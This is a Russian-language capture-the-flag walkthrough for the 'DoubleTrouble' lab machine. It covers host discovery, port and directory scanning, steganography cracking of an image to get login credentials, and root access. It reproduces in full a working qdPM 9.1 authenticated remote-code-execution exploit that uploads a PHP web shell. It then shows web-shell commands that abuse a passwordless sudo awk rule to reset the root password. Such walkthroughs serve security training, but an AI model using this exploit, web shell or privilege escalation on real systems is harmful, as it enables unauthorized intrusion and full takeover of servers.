Цель - получение прав доступа пользователя root(сложность: Easy)

Решение:
1.Ищем IP жертвы
```bash
  sudo netdiscover -r 10.0.2.0/24
```
Вывод: 10.0.2.5

2.Сканируем порты жертвы:
```
  nmap -sC -sV -A -oN double_trouble_nmap 10.0.2.5
```
Вывод:
<img width="1843" height="789" alt="2026-05-22_10-35-51" src="https://github.com/user-attachments/assets/6e52ab51-177f-4be1-a512-c409cf760ba7" />

3.Нам доступны открытые порты 22(ssh) и 80(http). С помощью утилиты gobuster(или feroxbuster) ищем скрытые директории:
```bash
  gobuster dir --url http://10.0.2.5 --wordlist /usr/share/wordlists/dirb/common.txt
```
Вывод:
<img width="1097" height="792" alt="2026-05-22_10-47-41" src="https://github.com/user-attachments/assets/b6398c08-c5ff-4a80-b3b6-797e38081199" />

4.По ссылке http://10.0.2.5/index.php открывается окно ввода email и пароля:
<img width="1849" height="780" alt="Pasted image 20260522110500" src="https://github.com/user-attachments/assets/63a7a20c-1e42-4075-8bde-b0ab36ce615e" />

5.Заметим, что есть директория с названием 'secret'. Открываем ссылку http://10.0.2.5/secret:\
<img width="492" height="183" alt="2026-05-22_10-52-00" src="https://github.com/user-attachments/assets/1af4cb7f-6af5-4f99-a23b-57526576ef59" />

6.Открыв jpg файл видим картинку. Скачаем:
<img width="1229" height="770" alt="2026-05-22_10-55-30" src="https://github.com/user-attachments/assets/fef1e7d1-fbcd-48d1-8bf4-be40a817b310" />

7.Далее, используем утилиту stegseek:
```bash
  stegseek doubletrouble.jpg /usr/share/wordlists/rockyou.txt
```
Вывод:
<img width="737" height="128" alt="Pasted image 20260522110056" src="https://github.com/user-attachments/assets/fb675371-9224-441e-9326-745974e808e9" />
8.Вот и заметили кое-что: утилита расшифровала картинку в читаемые данные в файл "doubletrouble.jpg.out". С помощью команды cat прочитаем содержимое файла:
Вывод:
<img width="820" height="176" alt="Pasted image 20260522110745" src="https://github.com/user-attachments/assets/c1acde5b-3fcd-46f1-a258-41021b00e84e" />

9.Вбиваем эти данные по ссылке http://10.0.2.5/index.php. Попадаем в аккаунт qdpm.
10.Ищем на exploit-db версию нашего "qdPM 9.1". К примеру я взял эксплоит "qdPM 9.1 - Remote Code Execution (RCE) (Authenticated) (v2)":
<img width="1822" height="583" alt="Pasted image 20260522111632" src="https://github.com/user-attachments/assets/d3941e26-54bb-491e-9dbd-63dad7afadf8" />

11.Создаём файл rce.py. Вставляем в rce.py эксплоит  Exploit Title: qdPM 9.1 - Remote Code Execution (RCE) (Authenticated):
```python
  # Google Dork: intitle:qdPM 9.1. Copyright © 2020 qdpm.net
  # Date: 2021-08-03
  # Original Exploit Author: Rishal Dwivedi (Loginsoft)
  # Original ExploitDB ID: 47954 (https://www.exploit-db.com/exploits/47954)
  # Exploit Author: Leon Trappett (thepcn3rd)
  # Vendor Homepage: http://qdpm.net/
  # Software Link: http://qdpm.net/download-qdpm-free-project-management
  # Version: <=1.9.1
  # Tested on: Ubuntu Server 20.04 (Python 3.9.2)
  # CVE : CVE-2020-7246
  # Exploit written in Python 3.9.2
  # Tested Environment - Ubuntu Server 20.04 LTS
  # Path Traversal + Remote Code Execution
  # Exploit modification: RedHatAugust
  
  #!/usr/bin/python3
  
  import sys
  import requests
  from lxml import html
  from argparse import ArgumentParser
  
  session_requests = requests.session()
  
  def multifrm(userid, username, csrftoken_, EMAIL, HOSTNAME, uservar):
      request_1 = {
          'sf_method': (None, 'put'),
          'users[id]': (None, userid[-1]),
          'users[photo_preview]': (None, uservar),
          'users[_csrf_token]': (None, csrftoken_[-1]),
          'users[name]': (None, username[-1]),
          'users[new_password]': (None, ''),
          'users[email]': (None, EMAIL),
          'extra_fields[9]': (None, ''),
          'users[remove_photo]': (None, '1'),
          }
      return request_1
  
  
  def req(userid, username, csrftoken_, EMAIL, HOSTNAME):
      request_1 = multifrm(userid, username, csrftoken_, EMAIL, HOSTNAME, '.htaccess')
      new = session_requests.post(HOSTNAME + 'index.php/myAccount/update', files=request_1)
      request_2 = multifrm(userid, username, csrftoken_, EMAIL, HOSTNAME, '../.htaccess')
      new1 = session_requests.post(HOSTNAME + 'index.php/myAccount/update', files=request_2)
      request_3 = {
          'sf_method': (None, 'put'),
          'users[id]': (None, userid[-1]),
          'users[photo_preview]': (None, ''),
          'users[_csrf_token]': (None, csrftoken_[-1]),
          'users[name]': (None, username[-1]),
          'users[new_password]': (None, ''),
          'users[email]': (None, EMAIL),
          'extra_fields[9]': (None, ''),
          'users[photo]': ('backdoor.php', '<?php if(isset($_REQUEST[\'cmd\'])){ echo "<pre>"; $cmd = ($_REQUEST[\'cmd\']); system($cmd); echo "</pre>"; die; }?>', 'application/octet-stream'),
          }
      upload_req = session_requests.post(HOSTNAME + 'index.php/myAccount/update', files=request_3)
  
  
  def main(HOSTNAME, EMAIL, PASSWORD):
      url = HOSTNAME + '/index.php/login'
      result = session_requests.get(url)
      #print(result.text)
      login_tree = html.fromstring(result.text)
      authenticity_token = list(set(login_tree.xpath("//input[@name='login[_csrf_token]']/@value")))[0]
      payload = {'login[email]': EMAIL, 'login[password]': PASSWORD, 'login[_csrf_token]': authenticity_token}
      result = session_requests.post(HOSTNAME + '/index.php/login', data=payload, headers=dict(referer=HOSTNAME + '/index.php/login'))
      # The designated admin account does not have a myAccount page
      account_page = session_requests.get(HOSTNAME + 'index.php/myAccount')
      account_tree = html.fromstring(account_page.content)
      userid = account_tree.xpath("//input[@name='users[id]']/@value")
      username = account_tree.xpath("//input[@name='users[name]']/@value")
      csrftoken_ = account_tree.xpath("//input[@name='users[_csrf_token]']/@value")
      req(userid, username, csrftoken_, EMAIL, HOSTNAME)
      get_file = session_requests.get(HOSTNAME + 'index.php/myAccount')
      final_tree = html.fromstring(get_file.content)
      backdoor = requests.get(HOSTNAME + "uploads/users/")
      count = 0
      dateStamp = "1970-01-01 00:00"
      backdoorFile = ""
      for line in backdoor.text.split("\n"):
          count = count + 1
          if "backdoor.php" in str(line):
              try:
                  start = "\"right\""
                  end = " </td"
                  line = str(line)
                  dateStampNew = line[line.index(start)+8:line.index(end)]
                  if (dateStampNew > dateStamp):
                      dateStamp = dateStampNew
                      print("The DateStamp is " + dateStamp)
                      backdoorFile = line[line.index("href")+6:line.index("php")+3]
              except:
                  print("Exception occurred")
                  continue
          #print(backdoor)
      print('Backdoor uploaded at - > ' + HOSTNAME + 'uploads/users/' + backdoorFile + '?cmd=whoami')
  
  if __name__ == '__main__':
      print("You are not able to use the designated admin account because they do not have a myAccount page.\n")
      parser = ArgumentParser(description='qdmp - Path traversal + RCE Exploit')
      parser.add_argument('-url', '--host', dest='hostname', help='Project URL')
      parser.add_argument('-u', '--email', dest='email', help='User email (Any privilege account)')
      parser.add_argument('-p', '--password', dest='password', help='User password')
      args = parser.parse_args()
      # Added detection if the arguments are passed and populated, if not display the arguments
      if  (len(sys.argv) > 1 and isinstance(args.hostname, str) and isinstance(args.email, str) and isinstance(args.password, str)):
              main(args.hostname, args.email, args.password)
      else:
          parser.print_help()
```

12.Запускаем эксплоит:
```bash
  python3 rce.py -url http://10.0.2.5/ -u otisrush@localhost.com -p otis666
```
<img width="1692" height="249" alt="Pasted image 20260522112757" src="https://github.com/user-attachments/assets/074b052f-4f7e-4122-bc8e-c4139271ec02" />

13.Теперь мы можем вводить команды CLI на этом сайте. Узнаём какие команды нам доступны без прав root:
```bash
  http://10.0.2.5/uploads/users/765280-backdoor.php?cmd=sudo%20-l -> Matching Defaults entries for www-data on doubletrouble:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User www-data may run the following commands on doubletrouble:
    (ALL : ALL) NOPASSWD: /usr/bin/awk
```
14.Команда awk используется без прав root. Используя это, установим новый пароль для пользователя рута на ssh:
```bash
  http://10.0.2.5/uploads/users/765280-backdoor.php?cmd=sudo%20awk%20'BEGIN%20{system(%22echo%20%27root:newpass123%27%20|%20chpasswd%22)}' 
```
теперь пароль - newpass123

15.Осталось только подключится через ssh по root:
```bash
  ssh root@10.0.2.5 Password: newpass123
```
<img width="1598" height="755" alt="Pasted image 20260522113851" src="https://github.com/user-attachments/assets/7cf9ad68-2378-44f6-aa15-7626ec9ba8c0" />
